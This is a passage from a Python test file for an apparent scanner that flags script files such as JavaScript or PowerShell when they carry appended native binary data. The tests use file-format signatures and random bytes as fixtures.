    assert split_clean_prefix(data) is None
    assert detect_script_type(_write(tmp_path, "dropper.js", data)) is None


def test_detect_script_type_appended_dos_stub_is_native(tmp_path):
    data = _prefix_with_tail_marker(b"This program cannot be run in DOS mode")
    assert detect_script_type(_write(tmp_path, "dropper.js", data)) is None


@pytest.mark.parametrize("marker", [
    b"\x7fELF",
    b"PK\x03\x04",
    b"7z\xbc\xaf\x27\x1c",
    b"Rar!\x1a\x07",
    b"\x1f\x8b\x08",
])
def test_detect_script_type_appended_archive_or_elf_signature_is_native(tmp_path, marker):
    data = _prefix_with_tail_marker(marker)
    assert split_clean_prefix(data) is None
    assert detect_script_type(_write(tmp_path, "dropper.js", data)) is None


def test_detect_script_type_bare_mz_in_tail_is_still_js(tmp_path):
    # Two random bytes appear by chance in large junk: a bare "MZ" is not a PE header.
    data = _prefix_with_tail_marker(b"MZ")
    assert split_clean_prefix(data) is not None
    assert detect_script_type(_write(tmp_path, "dropper.js", data)) == "js"


def test_detect_script_type_fully_random_ps1_is_native(tmp_path):
    data = random.Random(11).randbytes(100 * 1024)
    assert split_clean_prefix(data) is None
    assert detect_script_type(_write(tmp_path, "payload.ps1", data)) is None


def test_detect_script_type_short_clean_prefix_with_junk_is_native(tmp_path):
    data = b"var x = 1;\n" * 60  # 660 bytes, below MIN_CLEAN_PREFIX_BYTES
    assert len(data) < MIN_CLEAN_PREFIX_BYTES
    data += _junk()
    assert split_clean_prefix(data) is None
    assert detect_script_type(_write(tmp_path, "dropper.js", data)) is None


def test_analyze_script_file_clean_script_has_no_appended_data_finding(tmp_path):
    path = _write(tmp_path, "clean.js", (_APPENDED_JS_PREFIX + "// end of script\n").encode())
    findings = analyze_script_file(path, "js")
    assert not any(f.kind == "appended_data" for f in findings)
